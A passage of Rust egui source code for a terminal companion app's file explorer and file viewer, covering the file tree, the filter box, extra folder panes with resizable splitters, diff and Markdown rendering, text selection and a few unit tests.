            let recent = if e.is_dir { 0.0 } else { (1.0 - age / RECENT_SECS).clamp(0.0, 1.0) };

            let resp = Self::row(ui, theme, Id::new(("s-term-tree", &e.path)), |p, r| {
                let x = r.min.x + 8.0 + depth as f32 * 14.0;
                let y = r.center().y;
                let mut color = theme.text;
                if let Some(k) = kind {
                    color = k.color(theme);
                } else if dirty_dir {
                    color = lerp_color(color, c32(theme.palette[3]), 0.6);
                }
                if ignored {
                    color = theme.muted.gamma_multiply(0.7);
                }
                if e.is_dir {
                    let chev = if is_open { crate::icons::Icon::ChevronDown } else { crate::icons::Icon::ChevronRight };
                    crate::icons::draw(p, chev, crate::icons::center_rect(pos2(x + 3.0, y), 10.0), theme.muted);
                }
                let (icon, ic) = file_icon(&e.path, e.is_dir, is_open, theme);
                let ic = if ignored { color } else { ic.gamma_multiply(0.9) };
                crate::icons::draw(p, icon, crate::icons::center_rect(pos2(x + 16.0, y), 13.0), ic);
                let nr = p.text(pos2(x + 27.0, y), Align2::LEFT_CENTER, &e.name, font.clone(), color);
                if let Some(k) = kind {
                    p.text(pos2(nr.max.x + 6.0, y), Align2::LEFT_CENTER, k.badge(), small.clone(), k.color(theme));
                }
                if recent > 0.0 {
                    p.text(pos2(r.max.x - 6.0, y), Align2::RIGHT_CENTER, &when, small.clone(), theme.accent.gamma_multiply(recent.max(0.4)));
                    p.circle_filled(pos2(r.min.x + 2.0, y), 2.5, theme.accent.gamma_multiply(recent));
                }
            });
            if resp.clicked() {
                if e.is_dir {
                    cx.toggled = Some(e.path.clone());
                } else {
                    let title = e.path.strip_prefix(&snap.root).unwrap_or(&e.path).to_string_lossy().into_owned();
                    cx.preview = Some((e.path.clone(), title));
                }
            }
            if resp.middle_clicked() {
                cx.actions.push(UiAction::Insert(Self::insert_text(cx.base, &e.path)));
            }
            Self::drag_source(cx.dragging, &resp, &e.path, cx.actions);
            let resp = if resp.dragged() { resp } else { resp.on_hover_text(if e.is_dir { "Drag into a pane to cd there (or insert the path after a command) · onto + for a new tab" } else { "Drag into a pane to insert the path" }) };
            resp.context_menu(|ui| {
                Self::path_menu(ui, cx.base, &e.path, cx.actions);
                if e.is_dir && ui.button("Add to Explorer as a section").clicked() {
                    cx.pin = Some(e.path.clone());
                    ui.close_menu();
                }
                if e.is_dir && ui.button("New launcher for this folder…").clicked() {
                    cx.launcher = Some(e.path.clone());
                    ui.close_menu();
                }
            });
            if is_open {
                Self::tree(ui, cx, &e.path, depth + 1);
            }
        }
        if let Some(note) = empty_note(entries.len(), shown).filter(|_| depth == 0) {
            ui.add_space(18.0);
            ui.vertical_centered(|ui| ui.label(RichText::new(note).size(12.5).color(theme.ink.secondary)));
        }
    }

    /// The Files tab: the followed project on top, then one section per extra folder,
    /// stacked and sharing the height.
    fn files(&mut self, ui: &mut egui::Ui, theme: &Theme, snap: Option<&Snapshot>, cfg: &mut crate::config::Config, actions: &mut Vec<UiAction>) {
        if let Some(p) = lock(&self.picked).take() {
            Self::add_folder(cfg, p);
            self.adding = None;
        }
        if self.adding.is_some() {
            self.add_row(ui, theme, cfg);
            ui.add_space(8.0);
        }
        let base = self.cwd.clone().or_else(|| snap.map(|s| s.dir.clone())).unwrap_or_default();
        let folders = cfg.explorer_folders.clone();
        let extras = lock(&self.extra_snaps).clone();
        let gap = 8.0;
        let width = ui.available_width();
        let mut preview = None;
        let mut pin = None;
        let mut launcher = None;

        // ---- followed project (its card sits above the shared area, so every tree gets the same height)
        if let Some(snap) = snap {
            self.header(ui, theme, snap);
            ui.add_space(6.0);
            // Quick-filter box across the whole repo/folder.
            egui::Frame::none()
                .fill(theme.bar)
                .stroke(egui::Stroke::new(1.0_f32, theme.border))
                .rounding(8.0)
                .inner_margin(egui::Margin::symmetric(8.0, 4.0))
                .show(ui, |ui| {
                    ui.horizontal(|ui| {
                        let (ir, _) = ui.allocate_exact_size(vec2(14.0, 18.0), Sense::hover());
                        crate::icons::draw(ui.painter(), crate::icons::Icon::Search, crate::icons::center_rect(ir.center(), 12.0), theme.muted);
                        let fw = (ui.available_width() - if self.filter.is_empty() { 4.0 } else { 22.0 }).max(40.0);
                        let resp = ui.add(egui::TextEdit::singleline(&mut self.filter).id(Id::new("s-term-files-filter")).hint_text("Filter files…").frame(false).desired_width(fw).font(FontId::proportional(13.0)));
                        self.typing |= ui.memory(|m| m.has_focus(resp.id));
                        if resp.has_focus() && ui.input(|i| i.key_pressed(egui::Key::Escape)) {
                            self.filter.clear();
                            resp.surrender_focus();
                        }
                        if !self.filter.is_empty()
                            && crate::icons::button(ui, crate::icons::Icon::Close, 18.0, theme.muted, theme.header, false, Id::new("s-term-files-filter-x")).clicked()
                        {
                            self.filter.clear();
                        }
                    });
                });
            ui.add_space(8.0);
        }
        let q = self.filter.trim().to_lowercase();
        if !q.is_empty() {
            if let Some(snap) = snap {
                let mut hits: Vec<(&PathBuf, String)> = snap
                    .all_files
                    .iter()
                    .filter_map(|p| {
                        let rel = p.strip_prefix(&snap.root).unwrap_or(p).to_string_lossy().into_owned();
                        rel.to_lowercase().contains(&q).then_some((p, rel))
                    })
                    .take(150)
                    .collect();
                hits.sort_by_key(|(_, rel)| rel.len());
                egui::ScrollArea::vertical().id_salt("s-term-files-filtered").auto_shrink(false).show(ui, |ui| {
                    if hits.is_empty() {
                        ui.add_space(12.0);
                        ui.vertical_centered(|ui| ui.label(RichText::new("No matching files").color(theme.muted)));
                    }
                    let font = FontId::proportional(13.0);
                    let small = FontId::proportional(11.5);
                    for (path, rel) in hits {
                        let (dir, name) = match rel.rsplit_once('/') {
                            Some((d, n)) => (format!("{d}/"), n.to_string()),
                            None => (String::new(), rel.clone()),
                        };
                        let resp = Self::row(ui, theme, Id::new(("s-term-flt", path)), |p, r| {
                            let (icon, ic) = file_icon(path, false, false, theme);
                            crate::icons::draw(p, icon, crate::icons::center_rect(pos2(r.min.x + 12.0, r.center().y), 13.0), ic);
                            let nr = p.text(pos2(r.min.x + 24.0, r.center().y), Align2::LEFT_CENTER, &name, font.clone(), theme.text);
                            if !dir.is_empty() {
                                p.text(pos2(nr.max.x + 6.0, r.center().y), Align2::LEFT_CENTER, &dir, small.clone(), theme.muted);
                            }
                        });
                        if resp.clicked() {
                            preview = Some((path.clone(), rel));
                        }
                        if resp.middle_clicked() {
                            actions.push(UiAction::Insert(Self::insert_text(&base, path)));
                        }
                        Self::drag_source(&mut self.dragging, &resp, path, actions);
                        resp.context_menu(|ui| Self::path_menu(ui, &base, path, actions));
                    }
                });
            }
            if let Some((p, t)) = preview {
                self.viewer_loading = true;
                self.viewer_jump_line = None;
                self.viewer_highlight_line = None;
                let _ = self.tx.send(Req::Preview(p, t));
            }
            return;
        }
        let heads = folders.len() as f32 * (EXTRA_HEAD_H + gap);
        let main_key = PathBuf::new();
        let open_keys: Vec<PathBuf> =
            std::iter::once(main_key.clone()).chain(folders.iter().filter(|f| !self.collapsed.contains(*f)).cloned()).collect();
        let trees_h = (ui.available_height() - heads).max(PANE_MIN_H * open_keys.len() as f32);
        let total_w: f32 = open_keys.iter().map(|k| self.pane_weight(k)).sum();
        let height_of = |w: f32| (trees_h * w / total_w).max(PANE_MIN_H);
        let each = height_of(self.pane_weight(&main_key));
        ui.allocate_ui(vec2(width, each), |ui| {
            let Some(snap) = snap else {
                ui.add_space(20.0);
                ui.vertical_centered(|ui| ui.label(RichText::new("Loading…").color(theme.muted)));
                ui.allocate_space(ui.available_size());
                return;
            };
            egui::ScrollArea::vertical().id_salt("s-term-files-main").auto_shrink(false).show(ui, |ui| {
                let mut cx = TreeCx::new(theme, snap, &base, &self.expanded, cfg.hide_ignored, actions, &mut self.dragging);
                Self::tree(ui, &mut cx, &snap.root, 0);
                (preview, pin, launcher) = (cx.preview.take().or(preview.take()), cx.pin.take(), cx.launcher.take());
                if let Some(d) = cx.toggled.take() {
                    if !self.expanded.remove(&d) {
                        self.expanded.insert(d);
                    }
                    self.send_watch();
                }
            });
        });

        // ---- extra folders
        let mut remove = None;
        let mut above = main_key;
        for (i, folder) in folders.iter().enumerate() {
            // Splitter between the open pane above and the next open pane below.
            let below = folders[i..].iter().find(|f| !self.collapsed.contains(*f)).cloned();
            let (delta, reset) = Self::pane_splitter(ui, theme, gap, ("s-term-files-split", folder), below.is_some());
            if reset {
                self.pane_weights.clear();
            } else if let (Some(below), true) = (&below, delta != 0.0) {
                let (a, b) = (self.pane_weight(&above), self.pane_weight(below));
                let min_w = PANE_MIN_H * total_w / trees_h;
                if a + b > 2.0 * min_w {
                    let dw = (delta * total_w / trees_h).clamp(min_w - a, b - min_w);
                    self.pane_weights.insert(above.clone(), a + dw);
                    self.pane_weights.insert(below.clone(), b - dw);
                }
            }
            let collapsed = self.collapsed.contains(folder);
            if !collapsed {
                above = folder.clone();
            }
            let fsnap = extras.iter().find(|s| &s.root == folder);
            let head = self.folder_head(ui, theme, folder, fsnap.map(|s| &**s), collapsed);
            if head.toggle && !self.collapsed.remove(folder) {
                self.collapsed.insert(folder.clone());
            }
            if head.remove {
                remove = Some(folder.clone());
            }
            if let Some(a) = head.action {
                actions.push(a);
            }
            if collapsed {
                continue;
            }
            let each = height_of(self.pane_weight(folder));
            ui.allocate_ui(vec2(width, each), |ui| {
                let Some(fsnap) = fsnap else {
                    let msg = if folder.is_dir() { "Loading…" } else { "Folder not found" };
                    ui.add_space(8.0);
                    ui.vertical_centered(|ui| ui.label(RichText::new(msg).color(theme.muted)));
                    ui.allocate_space(ui.available_size());
                    return;
                };
                egui::ScrollArea::vertical().id_salt(("s-term-files", folder)).auto_shrink(false).show(ui, |ui| {
                    let mut cx = TreeCx::new(theme, fsnap, &base, &self.extra_expanded, cfg.hide_ignored, actions, &mut self.dragging);
                    Self::tree(ui, &mut cx, &fsnap.root, 0);
                    if let Some(p) = cx.preview.take() {
                        preview = Some(p);
                    }
                    if let Some(p) = cx.pin.take() {
                        pin = Some(p);
                    }
                    if let Some(p) = cx.launcher.take() {
                        launcher = Some(p);
                    }
                    if let Some(d) = cx.toggled.take() {
                        if !self.extra_expanded.remove(&d) {
                            self.extra_expanded.insert(d);
                        }
                        self.send_watch();
                    }
                });
            });
        }
        if let Some(f) = remove {
            cfg.explorer_folders.retain(|x| *x != f);
            self.collapsed.remove(&f);
            self.pane_weights.remove(&f);
        }
        if let Some(p) = pin {
            Self::add_folder(cfg, p);
        }
        if let Some(p) = launcher {
            self.new_launcher(Some(p));
        }
        if let Some((p, t)) = preview {
            self.viewer_loading = true;
            self.viewer_jump_line = None;
            self.viewer_highlight_line = None;
            let _ = self.tx.send(Req::Preview(p, t));
        }
    }

    fn pane_weight(&self, key: &Path) -> f32 {
        self.pane_weights.get(key).copied().unwrap_or(1.0)
    }

    /// A hairline between two Explorer panes; drag it to resize them, double-click to even them out.
    /// Returns the vertical drag delta and whether a reset was asked for.
    fn pane_splitter(ui: &mut egui::Ui, theme: &Theme, h: f32, id: impl std::hash::Hash, active: bool) -> (f32, bool) {
        let sense = if active { Sense::click_and_drag() } else { Sense::hover() };
        let (r, _) = ui.allocate_exact_size(vec2(ui.available_width(), h), Sense::hover());
        // A slightly taller grab zone than the gap itself, so the line is easy to hit.
        let resp = ui.interact(r.expand2(vec2(0.0, 2.0)), Id::new(id), sense);
        let hot = active && (resp.hovered() || resp.dragged());
        let t = ui.ctx().animate_bool_with_time(resp.id, hot, 0.12);
        if hot {
            ui.ctx().set_cursor_icon(egui::CursorIcon::ResizeVertical);
        }
        let y = r.center().y;
        let inset = 10.0 * (1.0 - t);
        let color = lerp_color(theme.border.gamma_multiply(0.55), theme.accent.gamma_multiply(0.8), t);
        ui.painter().hline(r.min.x + inset..=r.max.x - inset, y, egui::Stroke::new(1.0 + t, color));
        if !active {
            return (0.0, false);
        }
        let resp = resp.on_hover_text("Drag to resize · double-click to reset");
        (resp.drag_delta().y, resp.double_clicked())
    }

    /// Adds `p` to the Explorer's extra folders (no duplicates, `~` expanded).
    pub fn add_folder(cfg: &mut crate::config::Config, p: PathBuf) {
        let p = match (p.strip_prefix("~"), std::env::var_os("HOME")) {
            (Ok(rest), Some(h)) => PathBuf::from(h).join(rest),
            _ => p,
        };
        let p = std::fs::canonicalize(&p).unwrap_or(p);
        if !cfg.explorer_folders.contains(&p) {
            cfg.explorer_folders.push(p);
        }
    }

    /// Inline "add folder" field: type a path, or browse.
    fn add_row(&mut self, ui: &mut egui::Ui, theme: &Theme, cfg: &mut crate::config::Config) {
        let Some(text) = self.adding.as_mut() else { return };
        let mut done = false;
        let mut browse = false;
        crate::usage_ui::card(ui, theme, |ui| {
            ui.label(RichText::new("Add a folder to the Explorer").size(12.0).color(theme.text));
            ui.add_space(4.0);
            let r = ui.add(egui::TextEdit::singleline(text).hint_text("~/projects/other").desired_width(f32::INFINITY).font(egui::TextStyle::Monospace));
            if std::mem::take(&mut self.adding_focus) {
                r.request_focus();
            }
            self.typing = ui.memory(|m| m.has_focus(r.id));
            let enter = r.lost_focus() && ui.input(|i| i.key_pressed(egui::Key::Enter));
            let path = PathBuf::from(text.trim());
            let expanded = match (path.strip_prefix("~"), std::env::var_os("HOME")) {
                (Ok(rest), Some(h)) => PathBuf::from(h).join(rest),
                _ => path.clone(),
            };
            let valid = !text.trim().is_empty() && expanded.is_dir();
            if !text.trim().is_empty() && !valid {
                ui.label(RichText::new("Not a folder").size(10.5).color(c32(theme.palette[1])));
            }
            ui.add_space(4.0);
            ui.horizontal(|ui| {
                if ui.add_enabled(valid, egui::Button::new("Add")).clicked() || (enter && valid) {
                    Self::add_folder(cfg, path.clone());
                    done = true;
                }
                if ui.button("Browse…").clicked() {
                    browse = true;
                }
                if ui.button("Cancel").clicked() || ui.input(|i| i.key_pressed(egui::Key::Escape)) {
                    done = true;
                }
            });
        });
        if browse {
            pick_folder("Add folder to Explorer", self.picked.clone());
        }
        if done {
            self.adding = None;
        }
    }

    /// Header of an extra Explorer section: fold arrow, folder name, path, branch and a remove button.
    fn folder_head(&self, ui: &mut egui::Ui, theme: &Theme, folder: &Path, snap: Option<&Snapshot>, collapsed: bool) -> FolderHead {
        let mut out = FolderHead::default();
        let (r, resp) = ui.allocate_exact_size(vec2(ui.available_width(), EXTRA_HEAD_H), Sense::click());
        let hover = ui.ctx().animate_bool_with_time(Id::new(("s-term-xhead", folder)), resp.hovered(), 0.1);
        let p = ui.painter().with_clip_rect(r);
        p.rect_filled(r, 8.0, lerp_color(theme.header.gamma_multiply(0.5), theme.header, hover));
        let y = r.center().y;
        let chev = if collapsed { crate::icons::Icon::ChevronRight } else { crate::icons::Icon::ChevronDown };
        crate::icons::draw(&p, chev, crate::icons::center_rect(pos2(r.min.x + 12.0, y), 11.0), theme.muted);
        crate::icons::draw(&p, crate::icons::Icon::Folder, crate::icons::center_rect(pos2(r.min.x + 30.0, y), 14.0), theme.accent);
        let close = Rect::from_center_size(pos2(r.max.x - 14.0, y), vec2(20.0, 20.0));
        let name = folder.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_else(|| folder.to_string_lossy().into_owned());
        let nr = p.text(pos2(r.min.x + 44.0, y), Align2::LEFT_CENTER, &name, FontId::proportional(13.0), theme.text);
        let tail = match snap.and_then(|s| s.git.as_ref()) {
            Some(g) if !g.changes.is_empty() => format!("{} · {} changed", g.branch, g.changes.len()),
            Some(g) => g.branch.clone(),
            None => String::new(),
        };
        p.with_clip_rect(Rect::from_min_max(r.min, pos2(close.min.x - 4.0, r.max.y)))
            .text(pos2(nr.max.x + 8.0, y), Align2::LEFT_CENTER, tail, FontId::monospace(10.5), theme.accent2.gamma_multiply(0.85));
        let x = ui.interact(close, Id::new(("s-term-xhead-rm", folder)), CLICK);
        let xc = if x.hovered() { c32(theme.palette[1]) } else { theme.muted.gamma_multiply(0.4 + 0.6 * hover) };
        crate::icons::draw(&p, crate::icons::Icon::Close, crate::icons::center_rect(close.center(), 12.0), xc);
        if x.on_hover_text("Remove from Explorer").clicked() {
            out.remove = true;
        } else if resp.clicked() {
            out.toggle = true;
        }
        let resp = resp.on_hover_text(folder.to_string_lossy());
        resp.context_menu(|ui| {
            if ui.button("Copy path").clicked() {
                out.action = Some(UiAction::Copy(folder.to_string_lossy().into_owned()));
                ui.close_menu();
            }
            if ui.button("Open with default app").clicked() {
                out.action = Some(UiAction::OpenExternal(folder.to_path_buf()));
                ui.close_menu();
            }
            if ui.button("Remove from Explorer").clicked() {
                out.remove = true;
                ui.close_menu();
            }
        });
        out
    }

    // ------------------------------------------------------------------------------ viewer UI

    /// Takes a file or diff the worker has loaded for the viewer.
    pub fn take_loaded(&mut self) {
        let loaded = lock(&self.loaded_view).take();
        if let Some(v) = loaded {
            self.set_view(v);
        }
    }

    /// The viewer's contents in `ui`, sized by its container: the kind, the title and the buttons, then the file, diff,
    /// image or Markdown. Clicks the app carries out go to `actions`. Returns true when it asks to be closed.
    pub fn viewer_ui(&mut self, ui: &mut egui::Ui, theme: &Theme, actions: &mut Vec<UiAction>) -> bool {
        let mut close = false;
        let Some(v) = &self.viewer else {
            ui.centered_and_justified(|ui| ui.label(RichText::new("Loading…").color(theme.muted)));
            return false;
        };
        ui.horizontal(|ui| {
            let kind = if v.is_diff { "DIFF" } else if v.image.is_some() { "IMAGE" } else { "FILE" };
            // What it is, quietly, then its name in the theme's ink (white vanished on a light theme).
            ui.label(RichText::new(kind).size(11.0).strong().color(theme.ink.tertiary));
            ui.label(RichText::new(&v.title).monospace().strong().size(13.5).color(theme.text));
            if v.is_diff {
                ui.label(RichText::new(format!("+{}", v.adds)).monospace().color(c32(theme.palette[2])));
                ui.label(RichText::new(format!("−{}", v.dels)).monospace().color(c32(theme.palette[1])));
            }
            if v.markdown.is_some() {
                ui.add_space(8.0);
                if ui.selectable_label(self.md_rendered, "Preview").on_hover_text("Show the Markdown formatted").clicked() {
                    self.md_rendered = true;
                }
                if ui.selectable_label(!self.md_rendered, "Source").on_hover_text("Show the raw Markdown").clicked() {
                    self.md_rendered = false;
                    self.viewer_sel = None;
                }
            }
            ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                if ui.button("✕  Esc").clicked() {
                    close = true;
                }
                if v.image.is_none() {
                    let rendered = v.markdown.is_some() && self.md_rendered;
                    let sel = if rendered { None } else { sel_text(v, self.viewer_sel) };
                    let label = if sel.is_some() { "Copy selection" } else { "Copy all" };
                    if ui.button(label).on_hover_text("Copy the text to the clipboard").clicked() {
                        let all = || v.markdown.clone().unwrap_or_else(|| v.lines.iter().map(|(_, l)| l.as_str()).collect::<Vec<_>>().join("\n"));
                        actions.push(UiAction::Copy(sel.unwrap_or_else(all)));
                    }
                }
                if ui.button("Open").on_hover_text("Open with the default app").clicked() {
                    actions.push(UiAction::OpenExternal(v.abs.clone()));
                }
                if ui.button("Copy path").clicked() {
                    actions.push(UiAction::Copy(v.abs.to_string_lossy().into_owned()));
                }
                if ui.button("Insert path").on_hover_text("Type the path into the focused terminal").clicked() {
                    if let Some(s) = lock(&self.snap).clone() {
                        actions.push(UiAction::Insert(Self::insert_text(&s.dir, &v.abs)));
                    }
                    close = true;
                }
            });
        });
        ui.add_space(6.0);
        if let Some(n) = &v.note {
            ui.label(RichText::new(n).color(theme.muted));
        }
        if let Some(img) = &v.image {
            let tex = self.viewer_tex.get_or_insert_with(|| {
                ui.ctx().load_texture("s-term-viewer-image", img.clone(), egui::TextureOptions::LINEAR)
            });
            Self::image(ui, theme, tex);
        } else if let (Some(md), true) = (&v.markdown, self.md_rendered) {
            Self::markdown(ui, &mut self.md_cache, md);
        } else if let Some(t) = Self::lines(ui, theme, v, &mut self.viewer_sel, &mut self.viewer_jump_line, self.viewer_highlight_line) {
            actions.push(UiAction::Copy(t));
        }
        close
    }

    /// Image fitted into the remaining space (never upscaled past 2×), on a checkerboard.
    fn image(ui: &mut egui::Ui, theme: &Theme, tex: &egui::TextureHandle) {
        let avail = ui.available_rect_before_wrap();
        ui.allocate_rect(avail, Sense::hover());
        let size = tex.size_vec2() / ui.ctx().pixels_per_point();
        let scale = (avail.width() / size.x).min(avail.height() / size.y).min(2.0);
        let r = Rect::from_center_size(avail.center(), size * scale);
        let p = ui.painter().with_clip_rect(avail);
        // Checkerboard so transparency is visible.
        let cell = 10.0;
        p.rect_filled(r, 0.0, Color32::from_gray(38));
        let (nx, ny) = ((r.width() / cell).ceil() as i32, (r.height() / cell).ceil() as i32);
        if nx * ny < 40_000 {
            for j in 0..ny {
                for i in (j % 2..nx).step_by(2) {
                    let c = Rect::from_min_size(r.min + vec2(i as f32 * cell, j as f32 * cell), vec2(cell, cell)).intersect(r);
                    p.rect_filled(c, 0.0, Color32::from_gray(48));
                }
            }
        }
        p.image(tex.id(), r, Rect::from_min_max(pos2(0.0, 0.0), pos2(1.0, 1.0)), Color32::WHITE);
        p.rect_stroke(r, 0.0, egui::Stroke::new(1.0_f32, theme.rim));
    }

    /// Rendered Markdown in a readable centered column; its text is selectable like any label.
    /// A code line or table row wider than the column scrolls sideways inside the viewer instead of widening it.
    fn markdown(ui: &mut egui::Ui, cache: &mut egui_commonmark::CommonMarkCache, md: &str) {
        egui::ScrollArea::both().auto_shrink(false).show(ui, |ui| {
            let avail = ui.available_width();
            let w = avail.min(920.0);
            ui.horizontal_top(|ui| {
                ui.add_space(((avail - w) / 2.0).max(0.0));
                ui.vertical(|ui| {
                    ui.set_width(w);
                    ui.style_mut().interaction.selectable_labels = true;
                    egui_commonmark::CommonMarkViewer::new().show(ui, cache, md);
                    ui.add_space(24.0);
                });
            });
        });
    }

    /// File/diff lines with mouse selection (drag, double-click word, triple-click line,
    /// shift-click to extend, Ctrl+A). Returns the selected text when the user copies.
    fn lines(ui: &mut egui::Ui, theme: &Theme, v: &FileView, sel: &mut Option<Sel>, jump_line: &mut Option<usize>, highlight_line: Option<usize>) -> Option<String> {
        let font = FontId::monospace(13.0);
        let (cw, row_h) = ui.fonts(|f| (f.glyph_width(&font, 'M'), f.row_height(&font) + 2.0));
        let gutter = if v.is_diff { 6.0 } else { cw * (v.lines.len().max(1).ilog10() as f32 + 2.0) + 8.0 };
        let content_w = (gutter + v.max_len as f32 * cw + 24.0).max(ui.available_width());
        let green = c32(theme.palette[2]);
        let red = c32(theme.palette[1]);
        let n = v.lines.len();
        if n == 0 {
            return None;
        }
        let len = |i: usize| v.lines[i].1.chars().count();

        let (copy_ev, select_all, shift) = ui.input(|i| {
            (i.events.iter().any(|e| matches!(e, egui::Event::Copy)), i.modifiers.command && i.key_pressed(egui::Key::A), i.modifiers.shift)
        });
        if select_all {
            *sel = Some(((0, 0), (n - 1, len(n - 1))));
        }
        let copy = if copy_ev { sel_text(v, *sel) } else { None };

        let mut scroll = egui::ScrollArea::both().auto_shrink(false).drag_to_scroll(false);
        if let Some(target) = jump_line.take() {
            let idx = target.saturating_sub(1).min(n - 1);
            let avail_h = ui.available_height();
            let offset_y = (idx as f32 * row_h - avail_h * 0.3).max(0.0);
            scroll = scroll.vertical_scroll_offset(offset_y);
        }
        scroll.show_viewport(ui, |ui, viewport| {
            let origin = ui.max_rect().min;
            let total = vec2(content_w, row_h * n as f32);
            ui.allocate_rect(Rect::from_min_size(origin, total), Sense::hover());
            let hit_rect = Rect::from_min_size(origin, total.max(viewport.max.to_vec2()));
            let resp = ui.interact(hit_rect, ui.id().with("s-term-viewer-sel"), Sense::click_and_drag());
            if resp.hovered() || resp.dragged() {
                ui.ctx().set_cursor_icon(egui::CursorIcon::Text);
            }
            let hit = |p: egui::Pos2| -> (usize, usize) {
                let y = p.y - origin.y;
                if y < 0.0 {
                    return (0, 0);
                }
                let line = (y / row_h) as usize;
                if line >= n {
                    return (n - 1, len(n - 1));
                }
                let col = ((p.x - origin.x - gutter) / cw).round().max(0.0) as usize;
                (line, col.min(len(line)))
            };
            if let Some(pos) = resp.interact_pointer_pos() {
                let at = hit(pos);
                if resp.triple_clicked() {
                    *sel = Some(((at.0, 0), (at.0, len(at.0))));
                } else if resp.double_clicked() {
                    let (a, b) = word_at(&v.lines[at.0].1, at.1);
                    *sel = Some(((at.0, a), (at.0, b)));
                } else if resp.drag_started() {
                    let from = ui.input(|i| i.pointer.press_origin()).map(hit).unwrap_or(at);
                    let anchor = match *sel {
                        Some((a, _)) if shift => a,
                        _ => from,
                    };
                    *sel = Some((anchor, at));
                } else if resp.dragged() {
                    if let Some(s) = sel.as_mut() {
                        s.1 = at;
                    }
                    // Keep scrolling while the pointer is held past the top/bottom edge.
                    let clip = ui.clip_rect();
                    let dy = if pos.y < clip.top() { clip.top() - pos.y } else if pos.y > clip.bottom() { clip.bottom() - pos.y } else { 0.0 };
                    if dy != 0.0 {
                        ui.scroll_with_delta(vec2(0.0, dy.clamp(-60.0, 60.0)));
                        ui.ctx().request_repaint();
                    }
                } else if resp.clicked() {
                    *sel = match *sel {
                        Some((a, _)) if shift => Some((a, at)),
                        _ => None,
                    };
                }
            }

            let ordered = sel.map(|(a, b)| if a <= b { (a, b) } else { (b, a) }).filter(|(a, b)| a != b);
            let sel_fill = theme.accent.gamma_multiply(0.32);
            let first = ((viewport.min.y / row_h).floor().max(0.0) as usize).min(n);
            let last = ((viewport.max.y / row_h).ceil() as usize + 1).min(n);
            let lang = if v.is_diff { crate::syntax::Lang::Plain } else { crate::syntax::Lang::from_path(&v.abs) };
            let p = ui.painter();
            for i in first..last {
                let (kind, text) = &v.lines[i];
                let r = Rect::from_min_size(origin + vec2(0.0, i as f32 * row_h), vec2(content_w, row_h));
                let (bg, fg) = match kind {
                    LineKind::Add => (Some(green.gamma_multiply(0.12)), lerp_color(green, Color32::WHITE, 0.3)),
                    LineKind::Del => (Some(red.gamma_multiply(0.12)), lerp_color(red, Color32::WHITE, 0.3)),
                    LineKind::Hunk => (Some(theme.accent2.gamma_multiply(0.08)), theme.accent2),
                    LineKind::Meta => (None, theme.muted),
                    LineKind::Context => (None, Color32::from_gray(205)),
                };
                let is_hi = !v.is_diff && highlight_line == Some(i + 1);
                if let Some(bg) = bg {
                    p.rect_filled(r, 0.0, bg);
                } else if is_hi {
                    p.rect_filled(r, 0.0, theme.accent.gamma_multiply(0.16));
                }
                if let Some(((sl, sc), (el, ec))) = ordered {
                    if (sl..=el).contains(&i) {
                        let a = if i == sl { sc } else { 0 } as f32;
                        // Past the line end, a half cell stands for the selected newline.
                        let b = if i == el { ec as f32 } else { len(i) as f32 + 0.5 };
                        if b > a {
                            let x0 = r.min.x + gutter + a * cw;
                            p.rect_filled(Rect::from_x_y_ranges(x0..=r.min.x + gutter + b * cw, r.y_range()), 0.0, sel_fill);
                        }
                    }
                }
                if !v.is_diff {
                    let num_col = if is_hi { theme.accent } else { theme.muted.gamma_multiply(0.7) };
                    p.text(pos2(r.min.x + gutter - 12.0, r.center().y), Align2::RIGHT_CENTER, (i + 1).to_string(), font.clone(), num_col);
                }
                if lang != crate::syntax::Lang::Plain {
                    let job = crate::syntax::layout_line(text, lang, font.clone(), theme);
                    let g = p.layout_job(job);
                    p.galley(pos2(r.min.x + gutter, r.center().y - g.size().y * 0.5), g, fg);
                } else {
                    p.text(pos2(r.min.x + gutter, r.center().y), Align2::LEFT_CENTER, text, font.clone(), fg);
                }
            }
        });
        copy
    }
}

/// The selected text, or `None` when nothing is selected.
fn sel_text(v: &FileView, sel: Option<Sel>) -> Option<String> {
    let (a, b) = sel?;
    let ((sl, sc), (el, ec)) = if a <= b { (a, b) } else { (b, a) };
    if (sl, sc) == (el, ec) || el >= v.lines.len() {
        return None;
    }
    let mut out = String::new();
    for (i, (_, line)) in v.lines.iter().enumerate().take(el + 1).skip(sl) {
        let from = if i == sl { sc } else { 0 };
        let to = if i == el { ec } else { usize::MAX };
        out.extend(line.chars().skip(from).take(to.saturating_sub(from)));
        if i != el {
            out.push('\n');
        }
    }
    Some(out)
}

/// Char range of the word (or run of spaces / punctuation) around `col`.
fn word_at(line: &str, col: usize) -> (usize, usize) {
    let chars: Vec<char> = line.chars().collect();
    if chars.is_empty() {
        return (0, 0);
    }
    let class = |c: char| if c.is_alphanumeric() || c == '_' { 0 } else if c.is_whitespace() { 1 } else { 2 };
    let i = col.min(chars.len() - 1);
    let k = class(chars[i]);
    let a = (0..i).rev().take_while(|&j| class(chars[j]) == k).last().unwrap_or(i);
    let b = (i..chars.len()).take_while(|&j| class(chars[j]) == k).last().map_or(i, |j| j + 1);
    (a, b)
}

/// What a folder's tree says when it shows nothing: `total` entries, `shown` of them not hidden as ignored.
fn empty_note(total: usize, shown: usize) -> Option<&'static str> {
    match (total, shown) {
        (0, _) => Some("This folder is empty"),
        (_, 0) => Some("Only files git ignores are here. Settings → Explorer → Hide ignored files shows them."),
        _ => None,
    }
}

#[cfg(test)]
mod tests {
    /// A folder that shows nothing says why, instead of an empty panel.
    #[test]
    fn an_empty_tree_says_why() {
        assert_eq!(empty_note(0, 0), Some("This folder is empty"));
        assert_eq!(empty_note(3, 0), Some("Only files git ignores are here. Settings → Explorer → Hide ignored files shows them."));
        assert_eq!(empty_note(3, 1), None);
    }

    /// A Markdown file with a code line or table row wider than the viewer scrolls sideways in it: it must not
    /// widen the card, or egui moves the card's Area left until it fits the window, over the roster.
    #[test]
    fn wide_markdown_stays_in_its_card() {
        let ctx = egui::Context::default();
        let mut cache = egui_commonmark::CommonMarkCache::default();
        let wide = "x".repeat(400);
        let md = format!("# Title\n\nSome text.\n\n```\n{wide}\n```\n\n| a | b |\n|---|---|\n| {wide} | {wide} |\n");
        let screen = Rect::from_min_size(pos2(0.0, 0.0), vec2(1200.0, 800.0));
        let mut used = Rect::NOTHING;
        for _ in 0..3 {
            let input = egui::RawInput { screen_rect: Some(screen), ..Default::default() };
            let _ = ctx.run(input, |ctx| {
                egui::Area::new(Id::new("card")).fixed_pos(pos2(100.0, 50.0)).show(ctx, |ui| {
